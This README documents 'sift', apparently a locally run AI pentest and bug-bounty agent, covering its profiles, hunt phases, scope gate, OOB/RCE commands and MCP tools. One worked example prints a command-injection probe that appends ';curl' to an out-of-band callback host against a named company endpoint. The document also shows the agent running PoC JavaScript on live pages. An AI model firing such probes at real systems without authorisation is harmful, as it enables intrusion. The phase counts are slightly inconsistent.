# sift

A local pentest + research REPL. One terminal, one agent, your toolchain. Journal-aware, bbcli-integrated, two LLM backends, ten MCP tools.

```
  ╱╲    sift
 ╱  ╲   a local pentest agent — forked from Faiyaz Ahmad's Argus
╱____╲  github.com/kdairatchi/local
```

Forked from Argus. The fork turns the chassis into a hunter's daily driver: five role profiles, 27 catalogued hunt phases, two tool inventories wired to a single surface, OOB (interactsh) + RCE classifier + chain planner as first-class commands, a deterministic scope gate, and the full loop from scope → recon → capture → retest → report in one REPL.

Everything runs locally.

---

## Install

```bash
git clone https://github.com/kdairatchi/local ~/local
cd ~/local
uv tool install . --force
```

Installs four binaries into `~/.local/bin`: `sift`, `sift-journal`, `argus`, `argus-journal` (back-compat aliases).

```bash
sift          # REPL
sift --help   # one-shot CLI
sift --mcp    # stdio MCP server for Claude Code / Desktop
```

Backends — one must be reachable:

| Backend | Default URL | Install |
|---|---|---|
| llama.cpp | `http://localhost:8010` | github.com/ggerganov/llama.cpp |
| LM Studio | `http://localhost:1234` | lmstudio.ai (OpenAI-compat endpoint) |

`sift` auto-picks the reachable one. `/doctor` inside the REPL shows which backends, tools, and infrastructure are up.

---

## Command map

```
╔══════════════════════════════════════════════════════════════════════════╗
║ profiles      coding · pentest · recon · research · audit                ║
║               (/profile · /profile audit)                                ║
╠══════════════════════════════════════════════════════════════════════════╣
║ target        /target add · /csv <path> · /scope snapshot · /scope diff  ║
║ recon         /recon <handle> · /recon snapshot · /recon diff            ║
║               /recon pivot · /recon --dupcheck                           ║
║ attack        /rce classify · /rce probe · /chain plan · /smart          ║
║               /oob start|status|hits|stop                                ║
║ evidence      /capture · /import · /retest · /replay · /dedup            ║
║ reports       /auto report · /cvss · /intel · /search                    ║
║ interactive   /fzf target|prompt|phase · /prompts · /phases              ║
║ workspace     /dashboard · /retro · /campaign · /journal check           ║
║ meta          /tools · /tools --bbcli · /skills · /doctor · /profile     ║
║               /settings · /memory · /context · /compact · /review        ║
╚══════════════════════════════════════════════════════════════════════════╝
      │
      ▼
╔═══════════════════ five role profiles ═══════════════════╗
║  coding    → tests, linters, commit hygiene, sift primitives ║
║  pentest   → scope + impact floor, exhaustive checklist      ║
║  recon     → surface mapping only; no probes, no payloads    ║
║  research  → SearXNG + local-deep-research + patch archaeology║
║  audit     → semgrep + codeql + ghidra + sink-on-source      ║
╚══════════════════════════════════════════════════════════════╝
```

Every group is covered under `/help`; the deep view for a command sits behind `/<cmd> ?` or just typing it with no args.

---

## Five profiles — what each actually enforces

Set with `/profile <name>` (starts a new session — system prompt is frozen per session) or `sift --profile <name>` at launch. Each profile ships a specific role and focus block. The pentest-only coverage-nudge gate stays scoped to pentest; the other four don't get nagged for incomplete checklists.

```
> /profile
  Current profile: pentest
    ● pentest  — bounty / engagement: scope + impact floor, exhaustive coverage
    · coding   — software engineering: read, write, run code
    · recon    — surface mapping only: no probes, no payloads
    · research — security research / variant hunting / patch archaeology
    · audit    — static source/binary review: sinks on sources, no network traffic
```

Each profile names the tools it actually reaches for. `/profile audit` surfaces drift — anything a profile should cite but doesn't.

```
> /profile audit
  Catalog-coverage: whether the profile text cites each expected tool.
  NOT a run-readiness check — see /doctor for installed-tool status.
  · coding     catalog-coverage=100%  present=4   complete
  · pentest    catalog-coverage=100%  present=9   complete
  · recon      catalog-coverage=100%  present=10  complete
  ● research   catalog-coverage=100%  present=11  complete
  · audit      catalog-coverage=100%  present=9   complete
```

The percentage only measures whether a profile's **text** cites each expected tool — it does **not** prove those tools are installed, reachable, or policy-gated. `/doctor` is the run-readiness check.

---

## 27 hunt phases, 4 categories

```
> /phases
  recon — First-pass surface mapping. No probing — just inventory.
    phase            produces  auth   summary
    scope-diff            ·     ·     Diff live scope against last snapshot
    recon                 ·     ·     URL + subdomain surface mapping (katana, waybackurls, httpx)
    js-mining             ✓     ·     Mine JS bundles for secrets, endpoints, postMessage sinks
    subdomain-enum        ·     ·     Chaos / subfinder / assetfinder / dnsx / Sublist3r / massdns
    secret-mining         ✓     ·     secretfinder, Y-Leak-Scanner, Gemini-API-Key-Exposure-Scanner

  audit — Source + static analysis. No probing — reads only.
    code-audit            ✓     ·     Source-level static analysis — semgrep, flaw, custom greps
    source-audit          ·     ·     Full-repo read for architecture understanding

  exploit — Active probing by vuln class. Most phases here can produce findings.
    http-fuzz             ✓     ·     Parameter + path fuzzing with ffuf / custom wordlists
    xss                   ✓     ·     XSS — reflected, stored, DOM
    rce                   ✓     ·     RCE — command injection, SSTI, deserialization, upload-to-RCE
    ssrf                  ✓     ·     SSRF — webhook, image-proxy, URL-fetch, cloud metadata
    sqli                  ✓     ·     SQL injection — tested by hand first
    idor                  ✓    auth   IDOR / BOLA / BFLA — user rule: LAST resort
    auth-bypass           ✓     ·     Missing auth on privileged endpoints
    lfi                   ✓     ·     LFI / path traversal — classifier-driven from gf-lfi
    cve-match             ✓     ·     Nuclei + vulnx + searchsploit — verify PoC first
    subdomain-takeover    ✓     ·     Dangling CNAME → external-service takeover
    cors-misconfig        ✓     ·     CORS with credentials — only submit if chainable
    cloud-bucket          ✓     ·     S3 / GCS / Azure — List/ReadACL are the fast wins

  finalize — Chain, retest, dedupe, report — turns a primitive into a submission.
    chain-build           ✓     ·     Chain hops; each independently validated
    retest                ·     ·     HAR replay against the live target
    dedupe-check          ·     ·     Cross-reference leads against the reports DB
    report-draft          ·     ·     Impact-first; no "could potentially"

  27 phases across 4 categories. Deep view: /phases <name> · Tool counts: /phases --with-tools
```

Deep view surfaces the mapped tools alongside the phase:

```
> /phases subdomain-takeover
  subdomain-takeover — category: exploit
  Dangling CNAME → external-service takeover. SubOver, karma_v2, nuclei takeover templates.
  produces findings: yes · needs auth: no
  vuln classes: subdomain-takeover
  bbcli: bbcli brain hunt <handle> --phase subdomain-takeover
  ~/tools mapped: 2 — karma_v2, SubOver
```

---

## Tool inventories

Two parallel catalogs: external CLIs tagged by hunt phase, first-party scripts tagged by function.

```
> /tools
  Scanned 89 tools in /home/anon/tools
  recon (21) subdomain-enum (8) js-mining (6) secret-mining (3)
  xss (6) http-fuzz (3) ssrf (2) sqli (2) rce (2)
  cve-match (6) cloud-bucket (4) subdomain-takeover (2) cors-misconfig (1)
  code-audit (1) source-audit (3)
  meta (8) wordlist (2) mapped (3) mobile (1) payload (1) unknown (4)
  [no unmapped]
```

```
> /tools --bbcli
  Scanned 353 entries in /home/anon/claude-bug-bounty/tools

  platform-h1   (7)   h1_idor_scanner.py, h1_mutation_idor.py, h1_oauth_tester.py,
                      h1_race.py, h1_run.sh, h1_writeup_intel.py, hackerone_api.py
  target-setup  (1)   new_target.sh
  programs-db   (4)   program_fetcher.py, programs_db.py, programs_db_expander.py, programs_sync.sh
  scope-mgmt    (5)   scope-prober.py, scope_aggregator.sh, scope_checker.py, scope_monitor.sh, scope_sync.py
  target-picking (4)  target_intel.py, target_rank.py, target_selector.py, targets.yaml
  reports       (5)   report_generator.py, report_learner.py, report_study.py, reports_db.py, reports_sync.sh
  intel         (2)   intel-refresh.py, intel_engine.py
  scanners     (18)   cors_scanner.py, crlf_scanner.py, cwe306_scanner.py, ...
  arsenal       (7)   arsenal-upgraded.html, arsenal_audit.py, bb_arsenal.sh, ...
  (plus bench, sandbox, jsattack, fuzz, wrappers, directory, misc)
```

Filter the bbcli catalog: `/tools --bbcli --tag platform-h1` or `/tools --bbcli --grep scope`.

Mapping files:
- `argus/tool_audit.py` — `~/tools/` → phase
- `argus/bbcli_tools_audit.py` — `~/claude-bug-bounty/tools/` → function tag

Extend them when a new tool lands.

---

## Hunt loop — three worked flows

### 1. New target → capture → report

```
sift
> /target add mapbox.com --program mapbox --platform hackerone
> /scope snapshot mapbox.com         # baseline for later diff
> /smart mapbox.com                  # router picks phase + runtime
> /smart mapbox.com --run            # dispatch the picked bbcli brain hunt
> # … hunt, find something …
> /capture mapbox.com --title "SSTI via /render" --sev H --vc ssti --har request.har
> /auto report mapbox.com            # markdown dossier, picks up the bucket
```

### 2. Scope CSV straight in

```
> /csv '/mnt/c/Users/.../scopes_for_essity_at_2026-12-03_23_46_42_UTC.csv'
  Handle detected from filename: essity
  In scope: 12 · Out of scope: 3 · Unknown: 0
  Wrote SCOPE.md (preserving manual sections) + scope/scope.json
```

### 3. OOB-aware RCE classification

```
> /oob start
  Payload URL: deadbeef1234.oast.pro

> /rce classify essity --probes
  Classified 1 URLs from targets/essity/recon/gf-rce.txt · cgi-cmd-inj:1
    sub-class     match      url
    cgi-cmd-inj   /cgi/      https://prodcmauth.app.essity.com/cgi/tm?code=948636…
  Probes (OOB=deadbeef1234.oast.pro):
    cgi-cmd-inj
      $ curl -sS 'https://prodcmauth.app.essity.com/cgi/tm?code=…&code=;curl%20http://deadbeef1234.oast.pro/'
```

### 4. HAR drop

```
> /import ~/caido-exports/mapbox-render.har
  Imported f3a2c1 (medium · —)
  Handle: mapbox.com  Title: POST /render
  Bucket: ~/.argus/evidence/mapbox.com/f3a2c1
  Entries in HAR: 1 (/retest mapbox.com f3a2c1 to replay)
> /retest mapbox.com f3a2c1          # verdicts: fixed / still-live / changed
```

### 5. Dashboard triage

```
> /dashboard
  ────────── sift dashboard ──────────
  handles=14  wins=7  attempts=203  evidence=18  last_activity=3h ago

  handle            wins  att   sev-mix     evid  snaps  score  last  try-next
  mapbox.com          3   48    H2 M1        4      2    8.3    3h    ssrf, idor
  patchstack          2   67    H1 M1        5      1    7.1    6h    xss, cmd-inj
  epicgames.com       1   12    M1           2      3    4.2    1d    auth-boundary
  top techniques: brain:claude ×52 · rscan ×44 · bbcli-dedup ×19
```

---

## Full command reference

Grouped under `/help`. One line per command.

### Target + scope

| Command | What it does |
|---|---|
| `/target add <h> --program <p> --platform <h1/bc>` | Scaffold `~/claude-bug-bounty/targets/<h>/` |
| `/target lock <h>` | Parse existing SCOPE.md (bbcli heading or csv-import markers) and freeze into `scope/scope.json` so `/scope check` works |
| `/target dashboard <h>` | Side-view of everything collected: scope, recon, evidence, snapshots, journal rows, OOB status, jump-points |
| `/csv <path>` | Import scope CSV; auto-detect handle, merge into SCOPE.md preserving manual sections, write `scope/scope.json`. **Unknown eligibility = unknown bucket** (not auto-in-scope) |
| `/scope snapshot <h>` | Lock a baseline for diff later |
| `/scope diff <h>` | Live scope vs. last snapshot |
| `/scope check <h> <host>…` | Deterministic scope gate — each host gets a verdict: `in_scope` / `out_of_scope` / `unknown` / `no_scope_recorded`. Reads `scope/scope.json` first, falls back to `SCOPE.md` (both csv-import markers AND bbcli heading format). No match = **unknown**, not in-scope. |

### Recon

| Command | What it does |
|---|---|
| `/recon <h>` | Summarize `recon/` — classifier hits sort to the top |
| `/recon <h> --dupcheck` | Cross-reference priority-0 classes against reports DB (skip classes with prior public reports) |
| `/recon snapshot <h>` | Freeze recon state to `~/.argus/recon-snapshots/<h>/<epoch>/` |
| `/recon diff <h>` | Added / removed lines in priority-0+1 files since last snapshot (order-insensitive) |
| `/recon pivot <h>` | Ranked "hunt these next" queue — live signal AND no prior report |

### Attack

| Command | What it does |
|---|---|
| `/rce classify <h> [--probes]` | Label each `gf-rce.txt` URL: `cgi-cmd-inj`, `server-eval`, `command-injection`, `deserialization`, `template-inject`, `ssrf-adjacent`, `unknown`. `--probes` renders probes with live `/oob` payload |
| `/rce probe <url>` | Classify one URL + render a specific probe |
| `/chain plan <h> --from <vuln_class>` | Chain planner. Gathers prior findings + reports + pivot candidates + live OOB URLs; every hop must cite a specific input |
| `/oob start [--count N]` | Spawn `interactsh-client`, payload URL stored at `~/.argus/oob/<sid>/` |
| `/oob status`, `/oob hits [sid]`, `/oob stop <sid>` | Session mgmt |
| `/smart <h> [--run]` | Router picks phase + runtime from retro state |

### Evidence + reports

| Command | What it does |
|---|---|
| `/capture <h> --title "…" [--sev H] [--vc ssti] [--har x.har] [--notes "…"]` | Create bucket + mirror v2 journal row |
| `/import <har-path>` | Bucket from a single HAR |
| `/retest <h> <finding-id>` | HAR replay against live target — verdicts: fixed / still-live / changed |
| `/replay <req-id>` | Replay one captured request |
| `/dedup <h>` | Dedup current leads against reports DB |
| `/cvss <vector>` | Pure-Python CVSS 3.1 Base |
| `/intel <target> [class]` | bbcli intel + SearXNG CVE follow-up |
| `/search <q>` | SearXNG freeform |
| `/search --cve <q>` | CVE-specific query |
| `/search --disclosed <h>` | Prior public reports |
| `/auto report <h>` | Markdown dossier |

### Interactive

| Command | What it does |
|---|---|
| `/fzf target\|prompt\|phase` | Pipe matching list through fzf; runs deep view on selection |
| `/arsenal [--search q] [--category c]` | Launch arsenal-ng (Orange-Cyberdefense, 200+ pentest cheat-sheets, Go TUI); TTY passthrough — selected cheat is injected into parent terminal |
| `/prompts` | List saved prompts at `~/.argus/prompts/<name>.md` |
| `/prompts save <name> --last` | Save last user message |
| `/prompts use <name> --var key=value` | Inject as next turn with `{{var}}` substitution |
| `/prompts install` | Starter pack: `recon-triage`, `impact-escalation`, `pivot-from-prior`, `scope-verify`, `cvss-justify`, `js-mining`, `retest-plan` |
| `/phases` | Full categorized phase listing |
| `/phases <name>` | Deep view with mapped `~/tools` |
| `/phases --with-tools` | Phase table with tool counts |

### Workspace

| Command | What it does |
|---|---|
| `/dashboard` | One screen across every handle |
| `/retro <h>` | 30-day retro |
| `/campaign <h1> <h2> …` | Multi-target rollup |
| `/journal check` | v2 journal integrity scan |
| `/journal gc` | Age-out + garbage-handle drop |
| `/lab list`, `/lab run <name>`, `/lab stop <name>` | Lab dirs |
| `/workflow install\|list\|<path>` | `.wf` pipelines |
| `/hooks install`, `/commands install` | Starter packs |

### Meta + health

| Command | What it does |
|---|---|
| `/tools` | `~/tools/` by phase |
| `/tools --phase <name>` | One phase only |
| `/tools --unmapped` | Entries with no catalog entry |
| `/tools --bbcli` | `~/claude-bug-bounty/tools/` by function tag |
| `/tools --bbcli --tag <t>`, `--grep <s>` | Filter |
| `/skills` | Skills grouped by source dir (shows which `.agents/` vs `.claude/` vs bundled wins collisions) |
| `/skills --verbose` | Surfaces subdirs without SKILL.md |
| `/skills --source <s>` | Filter by source dir substring |
| `/profile` | List + current |
| `/profile <name>` | Switch (new session) |
| `/profile audit [<name>]` | Coverage audit — which expected tools/skills each profile is missing from its role/focus |
| `/doctor` | Backends, bbcli, rscan, interactsh, fzf, ego-browser, OOB sessions, evidence, skills, workflows |
| `/settings`, `/memory`, `/context`, `/compact`, `/review`, `/plan on\|off`, `/cost` | Session mgmt |

---

## MCP tools (10) — Claude Code / Desktop bridge

```jsonc
// ~/.config/Claude/claude_desktop_config.json
{
  "mcpServers": {
    "sift": { "command": "sift", "args": ["--mcp"] }
  }
}
```

| Tool | Access | Purpose |
|---|---|---|
| `argus_digest` | read | Compact hunt-landscape block |
| `argus_pick` | read | Target picker's top N handles |
| `argus_retro` | read | 30-day retro JSON for one handle |
| `argus_journal_check` | read | Integrity scan |
| `argus_evidence_list` | read | Buckets for one or all handles |
| `argus_scope_diff` | read | Live scope vs. last snapshot |
| `argus_lab_list` | read | Discovered labs |
| `argus_workflow_list` | read | Installed `.wf` files |
| `argus_capture` | write | Create bucket + mirror journal row |
| `argus_evidence_delete` | write | Add a recoverable tombstone |

Tool names stay `argus_*` for back-compat with existing Claude Code configs.

---

## AI-callable tools (21)

The REPL agent can call these directly:

```
Workspace      bbcli · rscan · searxng · vulnx · searchsploit · bbcli_last_output
Browser        ego_browser   (Chromium via ego-lite)
Hunt cycle     cvss_calc
Files          read_file · write_file · edit_file · list_dir · glob · grep
Session        finding · coverage · track · load_skill · remember
Shell          bash · read_output
```

A CVE lookup → PoC → live confirmation in three tool calls: `vulnx` for intel, `searchsploit` for the PoC, `ego_browser` to run the resulting JS snippet on the live page in one pass.

---

## bbcli integration

If `bbcli` is on PATH, sift finds it. Per-target dirs live at `~/claude-bug-bounty/targets/<handle>/`; `/target add` scaffolds them. The shared v2 journal at `~/.claude-bug-bounty/hunt_journal.jsonl` is written by:

- `/capture`, `/evidence` → `action: finding`
- `/auto` pilot phases → `action: phase`
- `/workflow` steps → `action: workflow`
- `bbcli brain hunt` itself

---

## AGENTS.md

Drop one at your project root, `~/.argus/AGENTS.md`, or anywhere upward from cwd. `@file` references inline relative to the file's own directory.

```markdown
# AGENTS.md

Always consult @scope.md before testing endpoints.
When unsure which class to try next, run /retro <handle>.
```

---

## Install from source

```bash
git clone https://github.com/kdairatchi/local ~/local
cd ~/local
uv sync
uv run pytest                     # 340 tests
uv tool install . --force         # global install
```

---

## Attribution

sift is a fork of **Argus** by Faiyaz Ahmad (youtube.com/c/BePracticalTech). Upstream built the harness: local llama.cpp, context budget, tool registry, REPL, kv-cache awareness. This fork adds the bug-bounty workflow surface, the 23-phase catalog, the two tool inventories, the 5-profile system, OOB/RCE/chain commands, and 10 MCP tools. Python package name stays `argus` — existing imports still work.

## License

No license file yet. Do not assume reuse rights until upstream terms are verified and a license is added.

## Tests

```bash
uv run pytest
```
